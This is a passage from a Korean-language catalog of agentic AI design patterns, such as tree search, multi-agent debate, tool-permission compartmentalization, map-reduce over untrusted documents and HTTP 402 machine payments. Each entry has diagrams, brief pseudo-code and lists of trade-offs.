권한 LLM(계획/도구, 원시 데이터 없음)과 격리 LLM(데이터 읽기, 도구 없음)으로 분리, 데이터는 심볼릭 변수로 전달.

### When to use

- 이메일/캘린더 어시스턴트
- 사용자 데이터 처리 예약 에이전트
- API 기반 챗봇

### Trade-offs: Pros

- 명확한 신뢰 경계
- 정적 분석과 호환
- 인젝션 공격 방지

### Trade-offs: Cons

- 복잡도 증가
- 두 모델 간 디버깅 어려움
- 변수 매핑 오버헤드

---

## Inference-Time Scaling

`inference-time-scaling` · [View Original →](https://agentic-patterns.com/patterns/inference-time-scaling/)

### Flow (ASCII)

```text
Problem ──▶ Assess Difficulty
                    │
      ┌─────────────┼─────────────┐
      ▼             ▼             ▼
    [Low]       [Medium]       [High]
      │             │             │
  Standard    N Attempts    Deep Search
      │             │             │
      └─────────────┴─────────────┘
                    │
               Select Best ──▶ Answer
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Problem] --> B{Difficulty?}
          B -->|Low| C[Standard]
          B -->|Medium| D[N Attempts]
          B -->|High| E[Deep Reasoning]
          C & D & E --> F[Select Best]
          F --> G[Answer]
```

### Example

```python
def solve_with_scaling(problem, budget=100):
    difficulty = estimate_difficulty(problem)
    if difficulty < 0.3:
        return standard_inference(problem)
    elif difficulty < 0.7:
        return best_of_n(problem, n=5)
    else:
        return deep_reasoning_with_search(problem)
```

### Problem

학습된 모델의 성능은 고정됨. 어려운 문제에 더 많은 계산을 할당하여 '더 깊이 생각'할 수 없음

### Solution

추론 시 추가 계산을 동적으로 할당: 여러 후보 생성, 확장된 추론 수행, 출력 반복 및 개선

### When to use

- 품질이 중요한 복잡한 추론 작업
- 검증 가능한 해결책이 있는 문제
- 정확도를 위해 지연이 허용될 때

### Trade-offs: Pros

- 어려운 작업에서 성능 극적 향상
- 더 큰 모델보다 비용 효율적
- 난이도별 동적 리소스 할당

### Trade-offs: Cons

- 응답 지연 증가
- 추론 비용 증가
- 임계점 이후 수확 체감

---

## Language Agent Tree Search (LATS)

`language-agent-tree-search-lats` · [View Original →](https://agentic-patterns.com/patterns/language-agent-tree-search-lats/)

### Flow (ASCII)

```text
        [Root]
       /   |   \
     [A]  [B]  [C]    ← Expand candidates
      |    |
    [A1] [B1]         ← UCB select best
      |
    [A1a]             ← Evaluate & backprop

Select ──▶ Expand ──▶ Evaluate ──▶ Backprop
```

### Flow (Mermaid)

```mermaid
flowchart TB
          R[Root] --> A[Path A]
          R --> B[Path B]
          A --> A1[A.1]
          A1 --> A2[A.2 Best]
          B --> B1[B.1]
          style A2 fill:#90EE90
```

### Example

```python
def search(root, iterations=50):
    for _ in range(iterations):
        node = select(root)  # UCB
        children = expand(node)  # LLM
        value = evaluate(node)  # LLM
        backpropagate(node, value)
    return best_path(root)
```

### Problem

선형 추론(ReACT)이 전략적 탐색이 필요한 복잡한 작업에서 국소 최적에 갇힘

### Solution

Monte Carlo 트리 탐색(MCTS)을 LLM과 결합하여 행동 생성, 평가, 역전파 수행

### When to use

- 다단계 추론
- 전략적 계획
- 복수의 유효한 접근법

### Trade-offs: Pros

- 체계적 탐색
- ReACT 대비 성능 향상

### Trade-offs: Cons

- 높은 LLM 호출 비용
- 파라미터 튜닝 필요

---

## Opponent Processor / Multi-Agent Debate

`opponent-processor-multi-agent-debate` · [View Original →](https://agentic-patterns.com/patterns/opponent-processor-multi-agent-debate/)

### Flow (ASCII)

```text
Task ──┬──▶ [Advocate] ──▶ Propose ──┐
       │                             │
       └──▶ [Critic]   ──▶ Challenge ┼──▶ Debate ──▶ Synthesis
                                     │
                              (Iterate)
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Task] --> B[Advocate]
          A --> C[Critic]
          B --> D[Debate]
          C --> D
          D --> E[Synthesized Decision]
```

### Example

```python
# Debate pattern for expenses
advocate = Agent(role="user_advocate")
auditor = Agent(role="company_auditor")

proposal = advocate.classify(expense)
challenge = auditor.review(proposal)
final = synthesize(proposal, challenge)
```

### Problem

단일 에이전트 결정은 확증 편향, 제한된 관점, 검증되지 않은 가정의 문제가 있음

### Solution

서로 다른 목표를 가진 대립 에이전트를 생성하여 토론하게 함으로써 사각지대와 미고려 대안을 발견

### When to use

- 균형 잡힌 관점이 필요한 결정
- 면밀한 검토가 필요한 중요한 선택
- 확증 편향에 취약한 작업

### Trade-offs: Pros

- 적대적 압박을 통한 편향 감소
- 사각지대와 트레이드오프 발견

### Trade-offs: Cons

- 2배 이상의 토큰 비용
- 해결 메커니즘 없이는 교착 가능

---

## Progressive Autonomy with Model Evolution

`progressive-autonomy-with-model-evolution` · [View Original →](https://agentic-patterns.com/patterns/progressive-autonomy-with-model-evolution/)

### Flow (ASCII)

```text
Model v1 ──▶ Heavy Scaffolding ──▶ [2000 tokens prompt]
    │
    ▼ (model upgrade)
Model v2 ──▶ Audit & Remove ──▶ [500 tokens prompt]
    │
    ▼ (model upgrade)
Model v3 ──▶ Minimal Prompt ──▶ [100 tokens prompt]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Model v1] --> B[Heavy Scaffolding]
          B --> C[Model v2 Released]
          C --> D[Remove Unnecessary]
          D --> E[Model v3 Released]
          E --> F[Minimal Prompt]
```

### Example

```python
# Before: 2000 tokens of instructions
system_prompt_v1 = """Check file exists, read contents,
plan changes, make minimal edits, verify syntax..."""

# After: Model internalized the steps
system_prompt_v2 = "Write clean, tested code."
```

### Problem

이전 모델용 에이전트 스캐폴딩이 모델 발전에 따라 불필요한 오버헤드가 되어 프롬프트 비대화, 토큰 낭비, 유지보수 부담 초래.

### Solution

모델 성능 향상에 따라 스캐폴딩을 적극적으로 제거. 시스템 프롬프트와 오케스트레이션 로직을 정기 감사하여 새 모델이 내재화한 것들 제거.

### When to use

- 새 모델 릴리스 시
- 시스템 프롬프트가 필요 이상으로 길 때
- 단순 작업에 복잡한 오케스트레이션

### Trade-offs: Pros

- 토큰 비용 절감
- 실행 속도 향상
- 유지보수 단순화

### Trade-offs: Cons

- 품질 검증 테스트 필요
- 모델 버전별 다른 설정 필요 가능
- 명시적 제어력 상실

---

## Specification-Driven Agent Development

`specification-driven-agent-development` · [View Original →](https://agentic-patterns.com/patterns/specification-driven-agent-development/)

### Flow (ASCII)

```text
Spec File ──▶ Parse ──▶ Task Graph ──▶ Scaffold
   (MD/JSON)                            │
                                        ▼
                        Generated Code ◀── [links to spec clause]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Spec File] --> B[Parse Spec]
          B --> C[Build Task Graph]
          C --> D[Scaffold Code]
          D --> E[Link to Spec Clauses]
          E --> F[Iterate via Spec Edits]
```

### Example

```python
if new_feature_requested:
    write_spec(update)
    agent.sync_with(spec)
# All artifacts link back to spec clauses
```

### Problem

수작업 프롬프트는 모호함의 여지가 있어 에이전트가 과잉 해석하거나 이해관계자 의도와 충돌할 수 있음

### Solution

공식 명세 파일을 에이전트의 주요 입력 및 진실의 원천으로 사용하고, 명세 편집을 통해서만 반복 작업

### When to use

- 복잡한 다단계 기능 개발
- 감사 친화적이고 반복 가능한 워크플로우
- 명확한 계약이 필요한 팀 협업

### Trade-offs: Pros

- 반복 가능, 감사 친화적, 쉬운 diff
- 명세에 대한 명확한 산출물 추적성

### Trade-offs: Cons

- 사전 명세 작성 노력 필요
- 명세 형식에 익숙하지 않은 팀의 학습 곡선

---

## Tool Capability Compartmentalization

`tool-capability-compartmentalization` · [View Original →](https://agentic-patterns.com/patterns/tool-capability-compartmentalization/)

### Flow (ASCII)

```text
        Monolithic Tool (RISKY)          Compartmentalized (SAFE)
        ┌─────────────────────┐           ┌─────────┐
        │  read + fetch +     │           │ READER  │ fs:read-only
        │  write ALL-IN-ONE   │    ──▶    └────┬────┘
        │  🔓 max surface     │                │  consent
        └─────────────────────┘           ┌────▼────┐
                                          │PROCESSOR│ net:allowlist
                                          └────┬────┘
                                               │  consent
                                          ┌────▼────┐
                                          │ WRITER  │ scoped perms
                                          └─────────┘
```

### Flow (Mermaid)

```mermaid
flowchart LR
          subgraph Old[Monolithic]
              A[Read+Fetch+Write]
          end
          subgraph New[Compartmentalized]
              R[Reader] -->|consent| P[Processor]
              P -->|consent| W[Writer]
          end
          Old --> New
```

### Example

```yaml
# tool-manifest.yml
email_reader:
  capabilities: [private_data, untrusted_input]
  permissions:
    fs: read-only:/mail
    net: none
issue_creator:
  capabilities: [external_comm]
  permissions:
    net: allowlist:github.com
```

### Problem

데이터 읽기, 웹 가져오기, 쓰기를 결합한 혼합 도구가 프롬프트 인젝션 공격 체인을 증폭시킴

### Solution

도구를 reader/processor/writer 마이크로 도구로 분리하고 격리된 권한과 명시적 호출별 동의 적용

### When to use

- 도구가 개인 데이터 처리
- 여러 기능 유형 결합
- 보안이 최우선

### Trade-offs: Pros

- 세밀한 보안 제어
- 모듈형 아키텍처와 잘 어울림

### Trade-offs: Cons

- 추가 도구 오버헤드
- 시간이 지나면 권한 비대화

---

## Disposable Scaffolding Over Durable Features

`disposable-scaffolding-over-durable-features` · [View Original →](https://agentic-patterns.com/patterns/disposable-scaffolding-over-durable-features/)

### Flow (ASCII)

```text
┌─────────────────────────────────────────────────┐
│           THE BITTER LESSON CYCLE               │
│                                                 │
│  New Model ──▶ Eval Scaffolding ──▶ Obsolete?  │
│       ▲               │                │        │
│       │          Still needed?     Discard      │
│       │               │                │        │
│       │          ──▶ Keep minimal ◀────┘        │
│       └─────────────────────────────────────────│
│                                                 │
│  Mindset: Build simple, throw away, repeat     │
└─────────────────────────────────────────────────┘
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[New Model Release] --> B{Eval Scaffolding}
          B -->|Obsolete| C[Discard]
          B -->|Still needed| D[Keep minimal]
          C --> E[Rebuild lightweight]
          D --> E
          E --> F[Focus on core value]
          F --> A
```

### Example

```python
# Instead of 3-month robust solution:
def quick_context_compressor(text):
    """Expect this to be obsolete by Q2"""
    return simple_summarize(text)

# Focus engineering on unique value
# that won't "fall into the model"
```

### Problem

모델 주변에 구축된 복잡한 기능이 차세대 모델의 네이티브 기능으로 인해 무용지물이 됨.

### Solution

도구를 임시 스캐폴딩으로 취급; 폐기될 것을 예상하고 가장 단순한 솔루션 구축.

### When to use

- 모델 보완 기능 구축 시
- 빠른 모델 개선 주기
- 장기 투자보다 제품 민첩성이 필요할 때

### Trade-offs: Pros

- 새 모델에 빠른 적응
- 낮은 엔지니어링 투자 리스크
- 우회 방법 대신 고유 가치에 집중

### Trade-offs: Cons

- 낭비처럼 느껴질 수 있음
- 과잉 엔지니어링 피하기 위해 훈련 필요
- 청소하지 않으면 기술 부채 누적

---

## Explicit Posterior-Sampling Planner

`explicit-posterior-sampling-planner` · [View Original →](https://agentic-patterns.com/patterns/explicit-posterior-sampling-planner/)

### Flow (ASCII)

```text
┌─────────────────────────────────────┐
│         PSRL Loop                   │
└─────────────────────────────────────┘

Posterior ──▶ Sample Model ──▶ Compute Plan
    ▲                              │
    │                              ▼
    └──── Update ◀── Observe ◀── Execute

P(model|data) → sample → plan → act → reward
```

### Flow (Mermaid)

```mermaid
flowchart LR
          P[Posterior P(M|D)] --> S[Sample Model]
          S --> C[Compute Plan]
          C --> E[Execute]
          E --> O[Observe Reward]
          O --> U[Update Posterior]
          U --> P
```

### Example

```python
# PSRL-based agent loop
posterior = init_prior(task_models)

while not done:
    model = posterior.sample()
    plan = compute_optimal_plan(model)
    reward = execute(plan)
    posterior.update(observation, reward)
    # Natural language: LLM fills each step
```

### Problem

임기응변 휴리스틱에 의존하는 에이전트는 탐색을 제대로 못해 막다른 길에 토큰과 API 호출을 낭비한다.

### Solution

PSRL 알고리즘 내장: 태스크 모델에 대한 베이지안 사후 분포 유지, 모델 샘플링, 최적 계획 계산, 실행, 사후 분포 업데이트.

### When to use

- 탐색 중심 태스크
- 다단계 의사결정
- 원칙적인 탐색 필요

### Trade-offs: Pros

- 원칙적인 탐색
- 효율적인 토큰 사용
- 이론적 보장

### Trade-offs: Cons

- 구현 복잡도
- 사후 분포 계산 비용
- RL 전문 지식 필요

---

## Initializer-Maintainer Dual Agent

`initializer-maintainer-dual-agent` · [View Original →](https://agentic-patterns.com/patterns/initializer-maintainer-dual-agent/)

### Flow (ASCII)

```text
┌─── ONCE ─────────────────────────────────┐
│ Initializer ──▶ features.json            │
│              ──▶ init.sh                 │
│              ──▶ progress.txt            │
│              ──▶ First Commit            │
└──────────────────────────────────────────┘
                    ▼
┌─── EACH SESSION ─────────────────────────┐
│ Maintainer ──▶ Read git/progress         │
│            ──▶ Select next feature       │
│            ──▶ Implement + Test          │
│            ──▶ Commit + Update progress  │
└──────────────────────────────────────────┘
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant Init as Initializer
          participant FS as Filesystem
          participant Code as Coding Agent
          Note over Init: Runs ONCE
          Init->>FS: feature-list.json
          Init->>FS: init.sh, progress.txt
          Note over Code: Runs EACH session
          loop Session N
              Code->>FS: Read progress
              Code->>Code: Implement feature
              Code->>FS: Update & commit
          end
```

### Example

```bash
# Initializer creates foundation
project/
  feature-list.json  # All features, passes=false
  progress.txt       # Running log
  init.sh            # One-command bootstrap

# Maintainer session ritual
$ ./init.sh && read_progress && implement_next
```

### Problem

단일 에이전트는 매 세션마다 과도한 설정(시간 낭비)을 하거나, 기반에 투자를 적게 하여(표류와 혼란 발생) 문제가 발생함

### Solution

두 개의 특화된 에이전트 사용: 초기화 에이전트가 기반을 한 번 만들고(기능, 환경, 추적), 유지보수 에이전트가 세션 간 점진적 개발 담당

### When to use

- 여러 세션이 필요한 프로젝트 (수일/수주)
- 50개 이상 기능이 있는 복잡한 애플리케이션
- 세션 간 컨텍스트 손실이 비용이 클 때

### Trade-offs: Pros

- 설정과 실행의 명확한 분리
- 세션 부트스트래핑으로 컨텍스트 손실 방지
- 효과적인 인간 팀 관행 반영

### Trade-offs: Cons

- 사전 기능 명세 필요
- 두 개의 프롬프트/설정 유지 필요
- 작은 단일 세션 작업에는 오버헤드

---

## LLM Map-Reduce Pattern

`llm-map-reduce-pattern` · [View Original →](https://agentic-patterns.com/patterns/llm-map-reduce-pattern/)

### Flow (ASCII)

```text
        MAP                    REDUCE
[Doc1] ──▶ Sandbox LLM ──┐
[Doc2] ──▶ Sandbox LLM ──┼──▶ Aggregate ──▶ Result
[Doc3] ──▶ Sandbox LLM ──┘
           (isolated)    (safe summaries only)
```

### Flow (Mermaid)

```mermaid
flowchart LR
          D1[Doc 1] --> S1[Sandbox]
          D2[Doc 2] --> S2[Sandbox]
          D3[Doc 3] --> S3[Sandbox]
          S1 --> R[Reduce]
          S2 --> R
          S3 --> R
          R --> O[Output]
```

### Example

```python
results = []
for doc in untrusted_docs:
    # Sandboxed: constrained output
    ok = sandbox_llm("Invoice? yes/no", doc)
    results.append(ok)
# Reduce: no raw docs here
final = reduce(results)
```

### Problem

모든 데이터를 하나의 컨텍스트에서 처리하면 단일 오염된 문서가 전체 추론을 조작할 수 있음

### Solution

Map: 샌드박스된 LLM이 각 문서를 독립 처리. Reduce: 정제된 출력만 집계

### When to use

- 신뢰할 수 없는 문서 처리
- 파일 분류/트리아지
- N-to-1 결정

### Trade-offs: Pros

- 오염된 항목 격리
- 확장 가능한 병렬 처리

### Trade-offs: Cons

- 출력 검증 필요
- 오케스트레이션 오버헤드

---

## Oracle and Worker Multi-Model

`oracle-and-worker-multi-model` · [View Original →](https://agentic-patterns.com/patterns/oracle-and-worker-multi-model/)

### Flow (ASCII)

```text
Request ──▶ Worker(Sonnet) ──┬──▶ Execute ──▶ Done
                             │
                        [Stuck?]
                             │
                             └──▶ Oracle(o3) ──▶ Strategy ──▶ Worker
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Request] --> B[Worker]
          B --> C{Stuck?}
          C -->|No| D[Execute]
          C -->|Yes| E[Oracle]
          E --> F[Strategy]
          F --> B
          D --> G[Done]
```

### Example

```python
worker = Agent(model="sonnet-4")
oracle = Agent(model="o3")

result = worker.execute(task)
if worker.is_stuck():
    strategy = oracle.consult(context)
    result = worker.execute(strategy)
```

### Problem

단일 모델은 성능과 비용 사이의 트레이드오프 발생. 강력한 모델은 일상 작업에 비쌈

### Solution

2단계 시스템: 빠른 Worker(Sonnet)가 대량 작업 처리, 비싼 Oracle(o3/Gemini)은 고수준 추론과 디버깅에만 사용

### When to use

- 일상적 작업과 복잡한 작업이 혼재
- 비용 최적화가 중요한 경우
- Worker가 막힐 수 있는 작업

### Trade-offs: Pros

- 프론티어 모델의 비용 효율적 사용
- 전문화된 AI 팀 접근방식

### Trade-offs: Cons

- 오케스트레이션 복잡성
- 모델 전환으로 인한 지연

---

## Progressive Complexity Escalation

`progressive-complexity-escalation` · [View Original →](https://agentic-patterns.com/patterns/progressive-complexity-escalation/)

### Flow (ASCII)

```text
Tier 1: Research ──▶ Present to Human
           │ (proven reliable)
           ▼
Tier 2: Research ──▶ Draft ──▶ Human Approves
           │ (proven reliable)
           ▼
Tier 3: Research ──▶ Draft ──▶ Auto-Send (if conf > 0.8)
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Tier 1: Info Gathering] --> B{Reliable?}
          B -->|Yes| C[Tier 2: Draft + Approval]
          C --> D{Reliable?}
          D -->|Yes| E[Tier 3: Autonomous]
```

### Example

```python
class AgentCapabilities:
    def process(self, data):
        research = self.research(data)  # Tier 1
        if self.tier >= 2:
            draft = self.generate(research)
            if self.tier >= 3 and self.confidence > 0.8:
                return self.auto_execute(draft)
            return self.request_approval(draft)
        return self.present_findings(research)
```

### Problem

첫날부터 과도한 기능으로 에이전트를 배포하면 신뢰할 수 없는 출력, 실패한 구현, 자율 고위험 작업의 안전 문제 발생.

### Solution

저복잡도 고신뢰 작업부터 시작하여, 모델 개선과 신뢰 구축에 따라 능력 티어를 통해 점진적으로 복잡한 기능 잠금 해제.

### When to use

- 프로덕션 에이전트 배포 시
- 고위험 또는 규제 도메인
- 내부 자동화 도구 구축

### Trade-offs: Pros

- 제한된 폭발 반경으로 위험 완화
- 이해관계자 신뢰 구축
- 우아한 성능 저하

### Trade-offs: Cons

- 전체 자동화 이점 지연
- 티어 관리 복잡성
- 승격 마찰

---

## Stop Hook Auto-Continue Pattern

`stop-hook-auto-continue-pattern` · [View Original →](https://agentic-patterns.com/patterns/stop-hook-auto-continue-pattern/)

### Flow (ASCII)

```text
Agent Turn ──▶ Stop Hook ──▶ Run Tests ──┐
                                         │
          ┌──────────────────────────────┘
          │ Fail?
          ▼
   Auto-Continue ──▶ Agent Fixes ──▶ [loop until pass]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent Turn End] --> B[Stop Hook]
          B --> C{Tests Pass?}
          C -->|Yes| D[Return to User]
          C -->|No| E[Continue Agent]
          E --> A
```

### Example

```javascript
// hooks config
{
  "on_stop": {
    "command": "./check_tests.sh",
    "auto_continue_on_failure": true
  }
}
```

### Problem

작업이 실제로 완료되지 않았음에도 (테스트 실패, 검사 미완료) 에이전트가 턴을 종료함

### Solution

각 턴 후 성공 기준을 확인하는 stop hook 사용; 기준 통과까지 에이전트 자동 계속 실행

### When to use

- 테스트 주도 개발 워크플로우
- 자율적 작업 완료가 필요할 때
- 샌드박스/컨테이너화된 환경

### Trade-offs: Pros

- 진정한 작업 완료 보장
- 수동 재프롬프트 불필요

### Trade-offs: Cons

- 무한 루프 위험
- 타임아웃 없으면 비용 폭주

---

## Tree-of-Thought Reasoning

`tree-of-thought-reasoning` · [View Original →](https://agentic-patterns.com/patterns/tree-of-thought-reasoning/)

### Flow (ASCII)

```text
                    [Problem]
                        │
            ┌───────────┼───────────┐
            ▼           ▼           ▼
        [Step A]    [Step B]    [Step C]
           │           │           │
       ┌───┴───┐   ┌───┴───┐       ✗
       ▼       ▼   ▼       ▼
    [A1]    [A2] [B1]    [B2]  ← evaluate
       │       ✗   ✓       ✗
       ▼           │
    [A1.1]    [best path]
```

### Flow (Mermaid)

```mermaid
flowchart TD
          P[Problem] --> A[Step A]
          P --> B[Step B]
          P --> C[Step C]
          A --> A1[A1] --> A11[A1.1]
          A --> A2[A2]
          B --> B1[B1 Best]
          B --> B2[B2]
          C --> X[Pruned]
```

### Example

```python
queue = [root_problem]
while queue:
    thought = queue.pop()
    for step in expand(thought):
        score = evaluate(step)
        queue.push((score, step))
return select_best(queue)
```

### Problem

선형 사고 연쇄는 복잡한 문제에서 막히고, 대안을 놓치거나 역추적에 실패함

### Solution

중간 사고의 탐색 트리를 탐색하고, 여러 단계를 확장하며, 커밋 전에 부분 솔루션을 평가

### When to use

- 복잡한 퍼즐 또는 계획 작업
- 여러 유효한 접근법 존재
- 역추적이 필요할 수 있음

### Trade-offs: Pros

- 더 많은 가능성 탐색
- 어려운 작업에서 신뢰성 향상

### Trade-offs: Cons

- 높은 계산 비용
- 좋은 스코어링 방법 필요

---

## Inversion of Control

`inversion-of-control` · [View Original →](https://agentic-patterns.com/patterns/inversion-of-control/)

### Flow (ASCII)

```text
Human: "Refactor UploadService to async"
       │
       ▼
┌─────────────────────────────────────────┐
│          Agent Decides HOW              │
│  ┌─────┐   ┌─────┐   ┌─────┐           │
│  │grep │──▶│edit │──▶│test │──▶ ...    │
│  └─────┘   └─────┘   └─────┘           │
│      (Agent orchestrates 87%)           │
└─────────────────────────────────────────┘
       │
       ▼
Human: Review PR (3%)
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Dev->>Agent: "Refactor UploadService to async"
          Agent->>Repo: git grep "UploadService"
          Agent->>Tools: edit_file
          Agent->>Tools: run_tests
          Agent-->>Dev: PR with green CI
```

### Example

```python
# Human provides goal, not steps
agent.run(
    goal="Refactor UploadService to async",
    tools=[grep, edit_file, run_tests, git],
    guardrails=["no prod DB access", "tests must pass"]
)
# Agent decides: grep -> analyze -> edit -> test -> PR
```

### Problem

전통적인 '프롬프트가 조종사' 워크플로우는 인간이 모든 단계를 명시해야 해서 규모와 창의성이 제한됨

### Solution

에이전트에게 도구와 고수준 목표를 주고 오케스트레이션을 결정하게 함. 인간은 가드레일(10%)을 제공하고 에이전트가 실행(87%)을 담당

### When to use

- 순서가 불명확한 복잡한 다단계 작업
- 에이전트가 필요한 도구와 능력을 보유
- 중요 결정에 인간 감독이 가능

### Trade-offs: Pros

- 단계별 프롬프팅 없이 복잡한 작업으로 확장
- 에이전트 창의성과 문제 해결 능력 발휘
- 인간의 마이크로매니지먼트 부담 감소

### Trade-offs: Cons

- 에이전트 판단에 대한 신뢰 필요
- 안전을 위한 견고한 가드레일 필요
- 예상치 못한 경로 선택 가능

---

## Parallel Tool Call Learning

`parallel-tool-call-learning` · [View Original →](https://agentic-patterns.com/patterns/parallel-tool-call-learning/)

### Flow (ASCII)

```text
BEFORE (Sequential):  T1 ──▶ T2 ──▶ T3 ──▶ T4  (7s)

AFTER (RL-Learned Parallel):
    ┌── T1 ──┐
    ├── T2 ──┼──▶ Results ──▶ T4 ──▶ Done  (3.5s)
    └── T3 ──┘
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent] --> B[Batch 1: Parallel]
          B --> C[T1]
          B --> D[T2]
          B --> E[T3]
          C & D & E --> F[Aggregate]
          F --> G[Batch 2]
          G --> H[Done]
```

### Example

```python
# RL learns parallel patterns naturally
# No explicit parallelization code needed
job = client.fine_tuning.jobs.create(
    model="gpt-4o",
    method="rft",
    rft={"tools": tools, "grader": grader}
)
# Model discovers: batch independent calls
```

### Problem

에이전트가 병렬 실행 가능한 도구 호출도 순차적으로 실행하여 불필요한 지연 발생

### Solution

Agent RFT로 모델이 독립적인 도구 호출을 병렬화하도록 학습시켜 도구 실행이 빠를 때 40-50% 지연 감소

### When to use

- 도구 실행이 추론보다 빠른 경우
- 독립적인 정보 수집 작업
- 광범위한 탐색 단계

### Trade-offs: Pros

- 40-50% 지연 시간 감소
- RL 학습에서 자연스럽게 습득

### Trade-offs: Cons

- 동시 도구 실행 인프라 필요
- 피크 시 높은 자원 사용량

---

## Swarm Migration Pattern

`swarm-migration-pattern` · [View Original →](https://agentic-patterns.com/patterns/swarm-migration-pattern/)

### Flow (ASCII)

```text
Main ──▶ Scan (100 files) ──▶ Todo List ──▶ Spawn 10 Agents
                                              │
     ┌─────────────────────────────────────-──┘
     │  [10 files each, parallel]
     ▼
 Verify All ──▶ Consolidated PR
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Main Agent] --> B[Scan Codebase]
          B --> C[Create Todo: 100 files]
          C --> D[Spawn 10 Subagents]
          D --> E1[Agent 1: 1-10]
          D --> E2[Agent 2: 11-20]
          D --> E3[...]
          E1 --> F[Verify]
          E2 --> F
          F --> G[Merged PR]
```

### Example

```python
files = find("*.test.js", old_framework)
for batch in chunk(files, 10):
    spawn_agent(
        task=f"Migrate {batch} to new framework",
        auto_commit=True
    )
```

### Problem

대규모 코드 마이그레이션(프레임워크 업그레이드, 린트 수정)이 순차 처리 시 느림

### Solution

메인 에이전트가 10개 이상의 병렬 서브에이전트를 오케스트레이션하여 각각 파일 배치를 맵-리듀스 방식으로 마이그레이션

### When to use

- 프레임워크 마이그레이션 (Jest에서 Vitest 등)
- 여러 파일에 걸친 린트 규칙 배포
- API 업데이트 또는 코드 현대화

### Trade-offs: Pros

- 병렬화로 10배 이상 속도 향상
- 배치별 장애 격리

### Trade-offs: Cons

- 병렬 에이전트로 인한 높은 토큰 비용
- 잠재적 병합 충돌

---

## Conditional Parallel Tool Execution

`parallel-tool-execution` · [View Original →](https://agentic-patterns.com/patterns/parallel-tool-execution/)

### Flow (ASCII)

```text
Tools ──▶ Classify ──┬── Read-Only? ── Parallel ──┐
                     │                            │
                     └── Has-Write? ── Sequential ┴──▶ Results
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Tool Batch] --> B{All Read-Only?}
          B -->|Yes| C[Execute Parallel]
          B -->|No| D[Execute Sequential]
          C --> E[Results]
          D --> E
```

### Example

```python
def execute_batch(tools):
    if all(t.is_read_only for t in tools):
        return parallel_execute(tools)
    else:
        return sequential_execute(tools)

# FileRead, Grep: parallel
# FileWrite: sequential
```

### Problem

순차 도구 실행은 읽기 전용 작업에서 지연을 유발하지만, 병렬 실행은 상태 변경 도구에서 경쟁 조건 위험

### Solution

도구를 읽기 전용 또는 상태 변경으로 분류. 읽기 전용 배치는 병렬 실행, 상태 변경 작업은 순차 실행

### When to use

- 읽기와 쓰기 작업이 혼재된 경우
- 성능에 민감한 애플리케이션
- 단일 추론 단계에서 배치 도구 호출

### Trade-offs: Pros

- 빠른 병렬 읽기, 안전한 순차 쓰기
- 경쟁 조건 방지

### Trade-offs: Cons

- 배치 내 단일 쓰기가 전체 직렬화
- 정확한 도구 분류에 의존

---

---

## 402-First Machine Payments (Price-Before-Work Tool Purchases)

`402-first-machine-payments` · [View Original →](https://agentic-patterns.com/patterns/402-first-machine-payments/)

> 서버가 작업 전에 HTTP 402 가격 견적을 반환하고, 에이전트는 예산 한도에 맞을 때만 정확한 금액을 지불함.

### Diagrams & Code

```javascript
# Provider: operation id binds the request, payment, and cached result.
handle(request):
    bind_or_reject_operation_id(request) # same id cannot authorize a different purchase
    if cached_result(request.operation_id): return cached_result(request.operation_id)
    if not verify_authorization(request.payment): return 402, challenge(...)
    result = do_work_once(request.operation_id, request)
    settlement = settle_once(request.operation_id, request.payment)
    persist_result_and_receipt(request.operation_id, result, settlement)
    return 200, result, receipt(settlement)

# Buyer: all concurrent purchases share this durable budget ledger.
operation_id = stable_purchase_id(endpoint, task_intent, request_args)
response = get(endpoint)
if response.status != 402: return handle_normal_response(response)
quote = parse_challenge(response)
validate_quote_against_trusted_policy(quote)
reservation = budget.reserve_atomically(operation_id, quote.price, fee_cap, per_call_cap)
if not reservation: return decline()
response = retry_with_same_operation_id(endpoint, payload(sign(quote)))
reconcile_reservation_with_settlement(reservation, response) # retain on uncertainty
return response.deliverable, record_receipt(response)
```

```mermaid
sequenceDiagram
    participant B as Buying Agent
    participant P as Provider Server
    participant C as Chain / Facilitator
    B->>P: GET /capability (no auth)
    P-->>B: 402 + challenge {price, asset, payTo}
    B->>B: validate quote, reserve budget, sign exact amount
    B->>P: retry with payment payload
    P->>C: verify payment authorization
    C-->>P: valid authorization
    P->>P: perform work once
    P->>C: settle payment
    C-->>P: settled ✓
    P-->>B: 200 deliverable + receipt
```

### Problem

자율 에이전트는 작업 중 자신에게 없는 기능(긴 문서 요약, 계약서 엔터티 추출, 유료 데이터셋 조회)이 자주 필요함. API key/구독은 가입 절차가 필요하고, rate limit이 있는 무료 tier는 실제 작업량에 맞지 않으며, 작업 후 청구는 낯선 상대 사이에서 성립하지 않음. 제공자는 돈을 받지 못할까 두렵고, 구매 에이전트는 모르는 가격이나 무한 지출을 두려워함. 기계 간 구매 경로는 사람이 읽는 가입 절차 없이 두 문제를 동시에 풀어야 함.

### Solution

HTTP 402(Payment Required) 상태 코드를 협상 수단으로 써서 요청 흐름을 뒤집음: 서버는 작업 전에 견적을 내고, 클라이언트는 가격을 본 뒤에만 지불함. 1) Probe: 에이전트가 자격 증명 없이 endpoint를 호출함. 2) Challenge: 서버가 가격, 자산, 수신 주소, scheme, 만료를 담은 402를 반환하며, 작업도 송금도 아직 없음. 3) Budget check: 에이전트가 호출당 한도와 남은 예산을 비교하고, 서명 전에 durable ledger에 견적을 원자적으로 예약하며 자산, 네트워크, 수신자, 만료를 신뢰 정책으로 검증함. 4) Pay: 정확한 금액에 대해 ERC-3009 방식 등 결제 권한에 서명하고 재요청함. 5) 서버가 권한을 검증하고 작업하고 정산(직접 또는 facilitator 통해)한 뒤 결과와 정산 메타데이터를 반환함.

### When to use

- 에이전트가 작업 중 모르는 제공자에게서 작고 한정된 기능을 구매하는 경우
- 구매자가 자금이 있는 wallet과 작업별 고정 예산을 가진 경우
- API key 가입을 할 사람이 없는 경우

### Avoid when

